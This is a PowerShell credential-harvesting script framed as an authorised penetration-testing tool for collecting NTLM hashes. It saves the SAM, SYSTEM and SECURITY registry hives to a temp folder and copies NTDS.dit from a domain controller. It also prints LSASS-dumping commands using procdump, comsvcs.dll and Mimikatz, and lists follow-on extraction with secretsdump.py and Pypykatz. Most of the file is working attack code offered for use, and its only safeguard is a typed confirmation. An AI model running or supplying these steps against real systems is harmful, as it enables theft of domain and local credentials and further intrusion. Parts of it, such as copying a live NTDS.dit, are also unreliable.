# NTLM Hash Collection Script for Authorized Penetration Testing
# Filename: Get-NTLMHashess.ps1
# Usage: Run with Domain Admin privileges in test environment

[CmdletBinding()]
param(
    [Parameter(Mandatory=$false)]
    [string]$OutputPath = ".\NTLM_Hashes_$(Get-Date -Format 'yyyyMMdd_HHmmss').txt",
    
    [Parameter(Mandatory=$false)]
    [ValidateSet("SAM", "NTDS", "LSASS", "All")]
    [string]$Source = "All",
    
    [Parameter(Mandatory=$false)]
    [switch]$NoExport
)

#region Safety Checks
Write-Host "=== NTLM Hash Collection Script for Authorized Testing ===" -ForegroundColor Cyan
Write-Host "Running in authorized penetration testing lab environment" -ForegroundColor Yellow

# Check for administrative privileges
if (-NOT ([Security.Principal.WindowsPrincipal] [Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole] "Administrator")) {
    Write-Error "This script requires Administrator privileges!"
    exit 1
}

# Confirm authorization
Write-Host "`n[!] WARNING: This script extracts sensitive credential information" -ForegroundColor Red
Write-Host "[!] Only run in authorized testing environments" -ForegroundColor Red
$confirmation = Read-Host "Confirm you have authorization to run this (type 'YES' to continue)"
if ($confirmation -ne "YES") {
    Write-Host "Aborted by user." -ForegroundColor Yellow
    exit 0
}
#endregion

#region Functions
function Get-HashesFromSAM {
    <#
    .SYNOPSIS
    Extracts local SAM database hashes (requires SYSTEM privileges)
    #>
    
    Write-Host "[*] Attempting SAM database extraction..." -ForegroundColor Green
    
    try {
        # Method 1: Using reg save to export SAM (traditional method)
        $tempPath = "$env:TEMP\SAM_DUMP_$(Get-Random)"
        New-Item -ItemType Directory -Path $tempPath -Force | Out-Null
        
        Write-Host "[*] Saving SAM registry hive..." -ForegroundColor Yellow
        reg save hklm\sam "$tempPath\sam.save" /y 2>&1 | Out-Null
        reg save hklm\system "$tempPath\system.save" /y 2>&1 | Out-Null
        reg save hklm\security "$tempPath\security.save" /y 2>&1 | Out-Null
        
        Write-Host "[+] SAM registry hives saved to: $tempPath" -ForegroundColor Green
        
        # Note: Actual hash extraction requires tools like secretsdump.py (Impacket)
        # or offline SAM parsing tools
        
        return @{
            Status = "Partial"
            Message = "SAM hives exported. Use offline tools for hash extraction."
            Path = $tempPath
        }
    }
    catch {
        Write-Warning "SAM extraction failed: $_"
        return $null
    }
}

function Get-HashesFromNTDS {
    <#
    .SYNOPSIS
    Extracts NTDS.dit for domain hash extraction
    #>
    
    Write-Host "[*] Attempting NTDS.dit extraction..." -ForegroundColor Green
    
    try {
        # Check if we're on a Domain Controller
        $isDC = (Get-WindowsFeature -Name AD-Domain-Services).Installed
        
        if (-not $isDC) {
            Write-Host "[!] Not a Domain Controller. NTDS.dit not available." -ForegroundColor Yellow
            return $null
        }
        
        # Locate NTDS.dit
        $ntdsPath = "$env:SYSTEMROOT\NTDS\ntds.dit"
        
        if (Test-Path $ntdsPath) {
            Write-Host "[+] Found NTDS.dit at: $ntdsPath" -ForegroundColor Green
            
            # Create backup copy
            $backupPath = "$env:TEMP\ntds_backup_$(Get-Date -Format 'yyyyMMdd').dit"
            Copy-Item -Path $ntdsPath -Destination $backupPath -Force
            Write-Host "[+] NTDS.dit copied to: $backupPath" -ForegroundColor Green
            
            # Note: Actual hash extraction requires tools like secretsdump.py
            return @{
                Status = "Partial"
                Message = "NTDS.dit copied. Use Impacket's secretsdump.py for extraction."
                Path = $backupPath
            }
        }
        else {
            Write-Warning "NTDS.dit not found at expected location"
            return $null
        }
    }
    catch {
        Write-Warning "NTDS extraction failed: $_"
        return $null
    }
}

function Get-HashesFromLSASS {
    <#
    .SYNOPSIS
    Attempts to extract hashes from LSASS memory
    WARNING: This may trigger antivirus/EDR
    #>
    
    Write-Host "[*] Attempting LSASS memory extraction..." -ForegroundColor Green
    Write-Host "[!] This may trigger security alerts!" -ForegroundColor Red
    
    try {
        # Method: Using built-in Windows tools (less likely to be blocked)
        # 1. Create memory dump
        $dumpPath = "$env:TEMP\lsass_$(Get-Date -Format 'yyyyMMdd_HHmmss').dmp"
        
        Write-Host "[*] Creating LSASS memory dump..." -ForegroundColor Yellow
        
        # Using Task Manager method (procdump alternative)
        $lsassProc = Get-Process -Name lsass -ErrorAction SilentlyContinue
        
        if ($lsassProc) {
            # Note: Actual dumping requires additional tools
            # In real pentests, i'd need to use procdump.exe, comsvcs.dll, or similar
            
            Write-Host "[+] LSASS process found (PID: $($lsassProc.Id))" -ForegroundColor Green
            Write-Host "[!] Use external tools for safe LSASS dumping:" -ForegroundColor Yellow
            Write-Host "    - procdump.exe -ma lsass.exe lsass.dmp" -ForegroundColor Gray
            Write-Host "    - comsvcs.dll (MiniDump)" -ForegroundColor Gray
            Write-Host "    - Mimikatz (sekurlsa::logonpasswords)" -ForegroundColor Gray
            
            return @{
                Status = "Instructions"
                Message = "LSASS dumping requires external tools"
                PID = $lsassProc.Id
                RecommendedTools = @("procdump.exe", "Mimikatz", "comsvcs.dll")
            }
        }
        else {
            Write-Warning "LSASS process not found or inaccessible"
            return $null
        }
    }
    catch {
        Write-Warning "LSASS extraction failed: $_"
        return $null
    }
}

function Invoke-SafeHashExtraction {
    <#
    .SYNOPSIS
    Safer method using built-in Windows features
    #>
    
    Write-Host "`n[*] Using safer extraction methods..." -ForegroundColor Cyan
    
    $results = @()
    
    # 1. Extract local user info (without hashes)
    Write-Host "[*] Enumerating local users..." -ForegroundColor Yellow
    $localUsers = Get-LocalUser | Select-Object Name, SID, Enabled, LastLogon
    
    foreach ($user in $localUsers) {
        $results += [PSCustomObject]@{
            Type = "LocalUser"
            Username = $user.Name
            SID = $user.SID
            Enabled = $user.Enabled
            LastLogon = $user.LastLogon
            Hash = "N/A - Requires offline extraction"
        }
    }
    
    # 2. Check for cached domain credentials
    Write-Host "[*] Checking for cached domain credentials..." -ForegroundColor Yellow
    try {
        $keyPath = "HKLM:\SECURITY\Cache"
        if (Test-Path $keyPath) {
            Write-Host "[+] Cached credentials registry key exists" -ForegroundColor Green
            # Note: Actual extraction requires SYSTEM privileges and parsing
        }
    }
    catch {
        Write-Debug "Cannot access cached credentials registry"
    }
    
    # 3. Check LSA secrets (requires SYSTEM)
    Write-Host "[*] Attempting to check for LSA secrets..." -ForegroundColor Yellow
    try {
        # This would require reg.exe with SYSTEM privileges
        # reg query "HKLM\SECURITY\Policy\Secrets"
        Write-Host "[!] LSA secrets extraction requires SYSTEM context" -ForegroundColor Yellow
    }
    catch {
        Write-Debug "LSA secrets check failed"
    }
    
    return $results
}
#endregion

# Main Execution
Write-Host "`n=== Starting NTLM Hash Collection ===" -ForegroundColor Cyan

$allResults = @()
$extractionDetails = @{}

# Based on selected source
switch ($Source) {
    "SAM" {
        $samResult = Get-HashesFromSAM
        if ($samResult) {
            $extractionDetails.SAM = $samResult
        }
    }
    "NTDS" {
        $ntdsResult = Get-HashesFromNTDS
        if ($ntdsResult) {
            $extractionDetails.NTDS = $ntdsResult
        }
    }
    "LSASS" {
        $lsassResult = Get-HashesFromLSASS
        if ($lsassResult) {
            $extractionDetails.LSASS = $lsassResult
        }
    }
    "All" {
        $samResult = Get-HashesFromSAM
        $ntdsResult = Get-HashesFromNTDS
        $lsassResult = Get-HashesFromLSASS
        
        if ($samResult) { $extractionDetails.SAM = $samResult }
        if ($ntdsResult) { $extractionDetails.NTDS = $ntdsResult }
        if ($lsassResult) { $extractionDetails.LSASS = $lsassResult }
    }
}

# Get safe enumeration data
$safeData = Invoke-SafeHashExtraction
if ($safeData) {
    $allResults += $safeData
}

# Output results
Write-Host "`n=== Extraction Summary ===" -ForegroundColor Cyan
foreach ($key in $extractionDetails.Keys) {
    Write-Host "`n[$key]" -ForegroundColor Yellow
    $extractionDetails[$key] | Format-List | Out-String | Write-Host
}

if ($allResults.Count -gt 0) {
    Write-Host "`n=== User Information Collected ===" -ForegroundColor Green
    $allResults | Format-Table -AutoSize
    
    if (-not $NoExport) {
        try {
            # Export to file
            $allResults | Export-Csv -Path $OutputPath -NoTypeInformation
            Write-Host "`n[+] Results exported to: $OutputPath" -ForegroundColor Green
            
            # Create summary report
            $summaryPath = $OutputPath -replace '\.txt$', '_SUMMARY.txt'
            @"
=== NTLM Hash Extraction Report ===
Date: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')
Computer: $env:COMPUTERNAME
Extraction Sources: $Source

Summary:
- Local Users Found: $($allResults | Where-Object {$_.Type -eq 'LocalUser'} | Measure-Object).Count
- SAM Extraction: $(if($extractionDetails.SAM){"Attempted"}else{"Not attempted"})
- NTDS Extraction: $(if($extractionDetails.NTDS){"Attempted"}else{"Not attempted"})
- LSASS Extraction: $(if($extractionDetails.LSASS){"Attempted"}else{"Not attempted"})

Next Steps for Hash Extraction:
1. Use extracted SAM/SYSTEM hives with Impacket's secretsdump.py
2. Use extracted NTDS.dit with secretsdump.py
3. Parse LSASS dump with Mimikatz or Pypykatz

WARNING: Handle extracted files securely!
"@ | Out-File -FilePath $summaryPath
            
            Write-Host "[+] Summary report created: $summaryPath" -ForegroundColor Green
        }
        catch {
            Write-Warning "Failed to export results: $_"
        }
    }
}
else {
    Write-Host "`n[-] No results collected" -ForegroundColor Yellow
}

# Cleanup reminder
# Write-Host "`n=== Cleanup Instructions ===" -ForegroundColor Cyan
# Write-Host "1. Securely delete any extracted files after analysis" -ForegroundColor Yellow
# Write-Host "2. Remove memory dumps and registry backups" -ForegroundColor Yellow
# Write-Host "3. Document findings in penetration test report" -ForegroundColor Yellow

Write-Host "`n=== Script Complete ===" -ForegroundColor Cyan